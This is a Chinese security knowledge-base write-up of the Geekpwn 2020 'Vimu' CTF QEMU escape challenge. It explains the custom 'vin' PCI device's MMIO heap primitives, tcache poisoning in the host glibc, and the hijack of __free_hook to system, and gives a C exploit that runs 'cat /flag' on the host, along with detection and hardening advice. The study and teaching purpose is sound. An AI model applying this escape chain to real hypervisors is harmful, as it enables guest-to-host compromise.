---
id: binary-pwn-sandbox-escape-qemu-vimu-mmio-arbitrary-free-tcache-free-hook
title: Geekpwn2020 Vimu QEMU 自定义设备逃逸：vin 设备 MMIO 任意读写 + case1 任意 free mmap 假 chunk，宿主 tcache 投毒劫持 __free_hook 执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-vimu-mmio-arbitrary-free-tcache-free-hook-escape
tags:
- qemu
- virtualization
- escape
- sandbox-escape
- mmio
- arbitrary-free
- tcache
- free-hook
- ctf
- reverse
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V995
  verified_at: '2026-11-21T20:24:42+08:00'
  notes: 已对照原文并补读worker未读的14张图(04/09/10/12/14/15/17/18/19/20/21/23/24/25)及关键证据图16/22/26/27：vin_class_init(0x4242/0x8080)、tcache/arena_for_chunk与top检测、rwx TCG页、thread_heap+0xba0处0x5555567ae468 ELF指针、__free_hook=libc+0x3ed8e8/system=libc+0x4f440、flag{xxrw_test}输出均与卡一致；case1任意free/case3任意写/case4一次malloc/case7写0x30/case8无限malloc与伪代码相符；qemu-4.0.0为题构建基线非受影响版本未设versions；dedup对ccb-dev卡为不同原语/链，review成立；无sources/作者/文章ID。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-vimu-mmio-arbitrary-free-tcache-free-hook/
draft: false
kb_aliases:
- Geekpwn2020 Vimu
- QEMU escape Vimu
- vin 设备逃逸
- vin_mmio_read/vin_mmio_write
- 任意 free 假 chunk
- thread_arena tcache 投毒
- thread_heap 泄露 elfbase
- free_hook 改 system 逃逸
- edu.c 对比逆向
---

## 一句话结论

2020 Geekpwn G-escape 题 Vimu 在 qemu-4.0.0 中编入一个 strip 过的自定义 PCI 设备 `vin`：read 在 `choice==6` 时从 0x10000 的 mmap 缓冲区按 offset 任意读，write 按 addr 的倒数第三字节分派 case——case1 `free(mmap_base+offset)`（可用 mmap 内容伪造 chunk 后释放）、case3 任意写、case4 一次性 `malloc(8*offset)` 并存入设备结构、case7 对该 malloc 指针 0x30 内任意写、case8 不限次 malloc；利用 case1 把 mmap 中的假 chunk 投入宿主 QEMU 进程的 glibc tcache，借 thread_arena 结构泄露 ELF 基址与 GOT→libc，再用一次 case4 malloc 定位到 `__free_hook`、case7 写入 `system`，最后 case1 释放内容为 `cat /flag` 的 chunk，在宿主执行命令完成 VM→宿主逃逸。

## 原理

- **设备模拟在宿主用户态**：`vin` 通过 `PCIDeviceClass`/`memory_region_init_io` 注册 BAR，guest 内 root 打开 `/sys/devices/pci0000:00/0000:00:04.0/resource0` 并 mmap 后，MMIO 读写落到宿主 qemu 进程的 `vin_mmio_read/vin_mmio_write` 回调，回调中的任意读写/任意 free 直接影响宿主进程内存。
- **设备状态与初始化**：`vin_instance_init` 设置 `0x1AB0=0xFFFFFFF`、`0x1AB8=mmap64(NULL,0x10000,PROT_READ|PROT_WRITE,34,-1,0)`（随机地址的 rw 缓冲区，后续所有 offset 操作的基址）、`0x1AC0=1`（一次性 malloc 标志）、`0x1AC8=0`（保存 case4 分配指针）。
- **addr 编码**：MMIO 回调的 `addr` 中，低 16 位是 `offset`，倒数第三个字节（`(addr>>16)&0xff`）是 `choice`；`size` 由 guest 侧读写宽度决定——写 `uint64_t` 会触发两次 4 字节回调且 addr 递增 4，用例的 case 与 size 必须匹配（如 case8 要 size=1、case1 要 size=4）。
- **五个写原语**：case1 `free(base+offset)`（offset<0x10000-size，指针指向 mmap 缓冲区内部——可先用 case3 在缓冲区伪造完整 chunk 头）；case3 `memcpy(base+offset,&val,size)`；case4 仅一次 `*(0x1AC8)=malloc(8*offset)` 并递减 0x1AC0；case7 `memcpy(*(0x1AC8)+offset,&val,size)`（offset≤0x2F）；case8 `malloc(8*offset)` 不限次。读原语：choice==6 且 offset<0x10000-size 时 `memcpy(&dest, base+offset, size)`。
- **为什么能打宿主 glibc**：`free()` 把 mmap 区内的假 chunk 当作堆块处理，chunk 的 size/fd/N 标志全部由攻击者经 case3 布置。qemu 是多线程程序（调试时处理设备回调的是第 3 个线程），假 chunk 首先进入当前线程 tcache；想投 thread fastbin 会因 `arena_for_chunk` 按 `N=1` 把 `chunk_addr & 0xfffffffffc000000` 当 heap_info 解引用而崩，想投 unsorted bin 会因 `nextchunk >= top+size(top)` 检测失败——因此必须在当前线程的 tcache 链上做文章。
- **泄露链**：先伪造 0x400 大小的 chunk 作 tcache 链节点，借 mmap 任意读拿到 `thread_heap` 指针；`thread_heap & 0xffffff000000` 得到当前线程 malloc_state/heap 起始。调试发现该线程堆的固定偏移（约 +0xBA0）处的大 chunk 里存有一批稳定的 ELF 代码段指针，把 tcache 链的 fd 指向该地址即可读出 ELF 基址；再用同样方式把链指向 `free@GOT` 读出 libc 基址。
- **hijack**：ubuntu18.04 / libc-2.27 下 `__free_hook` 与 `system` 的偏移固定；把 tcache 链投毒让 case4 的一次性 `malloc` 返回 `__free_hook` 地址，case7 写入 `system`；在 mmap 缓冲区写入 `cat /flag\0`，case1 对该地址 `free()` 触发 `__free_hook(system)`，在宿主 qemu 进程执行命令。
- **两个易错点**：`tcache->counts[62]`（0x400 链）需先通过两次 free 预调为 2，否则 malloc 次数多于 free 会使计数下溢为 255，后续 free 被判定 tcache 满而走 unsorted bin 报错；本地调试时 MMIO 读写断点信号可能乱序，exp 在每步后加 `getchar()`（或 `sleep(0.1)`）同步。
- **排除的路线**：作者尝试过把假 chunk 直接放入 unsorted bin（被线程 arena 的 N 标志解引用与 top chunk 检测挡住）、触发 `main_arena` 的 `malloc_consolidate`（多线程下 `arena_get` 总返回当前线程 arena），还发现线程堆 +0x6000000 附近有 TCG `tcg/translate-all.c` 申请的 rwx 页（非后门）但未能把控制流导过去，最终选择 tcache→free_hook。

## 触发条件

- guest 内为 root（或可打开 PCI resource0），能 mmap 设备 BAR；qemu 启动参数包含 `-device vin` 且未启用阻断 mmap 的 `-sandbox`/seccomp 策略。
- 设备 MMIO 回调对 offset/choice 无严格校验，且 case1 允许对 mmap 缓冲区内部指针执行 `free`。
- 宿主 qemu 为 PIE/Full RELRO/NX/Canary 全开（本题 checksec 如是），但宿主 libc 有可泄露的 GOT 与 `__free_hook`（glibc 2.27）。
- 能接受多线程 tcache/arena 的不确定性并通过堆调试（gdb 附加宿主进程）确定偏移；题目基线为 qemu-4.0.0（challenge 构建版本，非上游受影响区间）。

## 利用步骤

1. **逆向**：qemu-system-x86_64 被 strip，搜索设备特征字符串并与 `hw/misc/edu.c` 对照恢复 `vin_instance_init`、`vin_mmio_read`、`vin_mmio_write`、`pci_vin_realize` 等函数，按 `PCIDeviceClass` 自建结构体确认 vendor/device id 与 BAR。
2. **打通原语**：mmap resource0；用 case3 在 mmap 缓冲区布置假 chunk（size、fd、N 标志），用 case1 触发 `free(base+offset)`；用 case6 读回缓冲区内容验证任意读写。
3. **泄露 thread_heap**：free 一个 0x400 的假 chunk 到 tcache，调整 tcache 计数，用 case6 读出 tcache/arena 相关指针并 `&0xffffff000000` 得到线程堆基址。
4. **泄露 ELF 基址**：把 0x400 tcache 链的 fd 指向 `thread_heap+0xBA0`（该处大 chunk 含稳定 ELF 指针），两次 case8 malloc + 一次 case1 free 走完链，再 case6 读出指针，减去 exp 中记录的代码偏移（`0x5555567ae468-0x555555554000`）得到 codebase。
5. **泄露 libc**：同样把链指向 `free@GOT`（codebase+0x1092330），读出 free 地址减 0x97950 得 libcbase。
6. **劫持**：把链投毒到 `free_hook`（libcbase+0x3ed8e8），用 case4 的一次性 malloc 返回该地址，case7 写入 `system`（libcbase+0x4f440）；用 case3 在 mmap 写入 `cat /flag`。
7. **触发**：case1 对 `cat /flag` 所在偏移执行 free，`__free_hook` 调用 `system("cat /flag")`，宿主输出 `flag{xxrw_test}`（本题实测），逃逸完成。
8. **远程投放**：`musl-gcc -Os` 编译 exp、strip 后 base64 分块经题目 SSH shell 上传（exp 内置 upload 脚本），本地调试用 getchar 对齐 MMIO 断点。

## PoC

exp 关键序列（C，省略错误处理；完整 exp 见原文）：

```c
unsigned char* mmio_mem;
void mmio_write(uint64_t addr, uint64_t v){ *((uint32_t*)(mmio_mem+addr)) = v; }
uint64_t mmio_read(uint32_t addr){ return *((uint64_t*)(mmio_mem+addr)); }

int main(){
  int fd = open("/sys/devices/pci0000:00/0000:00:04.0/resource0", O_RDWR|O_SYNC);
  mmio_mem = mmap(0,0x100000,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);

  /* 0x03xxxx: case3 写；0x01xxxx: case1 free；0x06xxxx: case6 读；0x08xxxx: case8 malloc */
  mmio_write(0x030008,0x400);                    // 在 mmap 内构造 0x400 假 chunk
  mmio_write(0x010010,0);                        // free(base+0x10) -> 进入当前线程 tcache
  mmio_write(0x030408,0x290);                    // 调整 chunk 内容
  mmio_write(0x010410,0);
  uint64_t thread_heap = mmio_read(0x060410);    // 读 tcache/arena 指针
  thread_heap &= 0xffffff000000;

  mmio_write(0x030010,thread_heap + 0xba0);      // tcache fd -> 含 ELF 指针的线程堆
  mmio_write(0x030014,thread_heap >> 32);
  *((uint8_t*)(mmio_mem+0x08007E)) = 0;          // case8 malloc(0x3f0)
  *((uint8_t*)(mmio_mem+0x08007E)) = 0;
  mmio_write(0x010010,0);                        // 走链后 free
  uint64_t codebase = mmio_read(0x060010) - (0x5555567ae468-0x555555554000);

  uint64_t free_got = 0x1092330 + codebase;      // 同样方法把链指向 free@GOT
  mmio_write(0x030010,free_got);
  mmio_write(0x030014,free_got >> 32);
  *((uint8_t*)(mmio_mem+0x08007E)) = 0;
  *((uint8_t*)(mmio_mem+0x08007E)) = 0;
  mmio_write(0x010010,0);
  uint64_t libcbase = mmio_read(0x060010) - 0x97950;

  uint64_t free_hook = libcbase + 0x3ed8e8;
  uint64_t system_addr = libcbase + 0x4f440;
  mmio_write(0x030010,free_hook);                // 投毒链 -> __free_hook
  mmio_write(0x030014,free_hook >> 32);
  *((uint8_t*)(mmio_mem+0x08007E)) = 0;
  *((uint8_t*)(mmio_mem+0x04007E)) = 0;          // case4 一次性 malloc 返回 free_hook
  *((uint64_t*)(mmio_mem+0x070000)) = system_addr; // case7 写入 system

  mmio_write(0x030010,0x20746163);               // "cat "
  mmio_write(0x030014,0x616c662f);               // "flag/"
  mmio_write(0x030018,0x067);                    // "g"
  mmio_write(0x010010,0);                        // free("cat /flag") -> system()
}
```

## 变体与关联

- 与 [[binary-pwn-sandbox-escape-qemu-pci-mmio-oob-function-pointer-escape]] 对比：ccb-dev 是"buffer[index] 越界读写 → 改 log_handler 函数指针"；Vimu 的 `vin` 没有简单 OOB，而是把 MMIO 操作设计成"任意 free/任意写/一次性任意 malloc"的堆原语，最终打宿主 glibc tcache 与 `__free_hook`——两者都是自定义 PCI 设备逃逸，但原语与利用面完全不同。
- 同路径其它虚拟化逃逸可参考 `binary-pwn-sandbox-escape-qemu-tulip-descriptor-length-oob-function-pointer.md`（网卡描述符 OOB）、`cve-2020-14364-qemu-ehci-usb-oob-arbitrary-rw-escape.md`（EHCI USB OOB 任意读写）、`binary-pwn-sandbox-escape-bhyve-e82545-udp-tso-checksum-oob-stack-rop.md`（bhyve 网卡栈 ROP）、`binary-pwn-sandbox-escape-virtualbox-lsilogic-vboxscsi-hgcm-phgcmport-rop.md`（VirtualBox ROP）。
- 变体边界：若宿主 glibc 无 `__free_hook`（≥2.34）或启用 tcache safe-linking（≥2.32），需改用其它目标（`_IO_list_all`、`exit_funcs`）或对 tcache fd 做编码；若 qemu 启用 `-sandbox on` 或 seccomp 限制宿主系统调用，`system` 执行会被拦截。
- 作者的路线总结：QEMU 设备题分"自定义设备有漏洞"与"改造原有设备需源码比对"两类；本题注入点全在设备自身逻辑（mmap 缓冲区的任意 free），无需对比上游源码。

## 检测与防御

- **设备代码审计**：MMIO 回调必须校验 offset/choice 上下界与 size，禁止把 guest 可控的 mmap 指针送入 `free`/`malloc` 等堆管理器；对一次性/多次分配的计数与指针做完整性检查。
- **QEMU 运行加固**：启用 `-sandbox on`、seccomp 白名单与最小权限用户运行 qemu；宿主 glibc 使用 safe-linking/无 `__free_hook` 版本；关闭不必要的自定义设备与 BAR 映射。
- **利用检测（题目/分析视角）**：guest 内对 PCI resource0 的 mmap 与高频 MMIO 读写、宿主 qemu 进程中出现异常的 free 链/arena 异常（`free(): invalid pointer`、tcache 计数异常）、mmap 区域内的伪造 chunk 头，均可作为逃逸行为特征；flag 文件只读挂载并限制 qemu 执行 `system` 的权限。
- **CTF 出题侧**：PIE/Full RELRO 只能提高门槛，真正的修复是设备逻辑边界校验；不要把裸 `free` 暴露给 guest 可控指针。
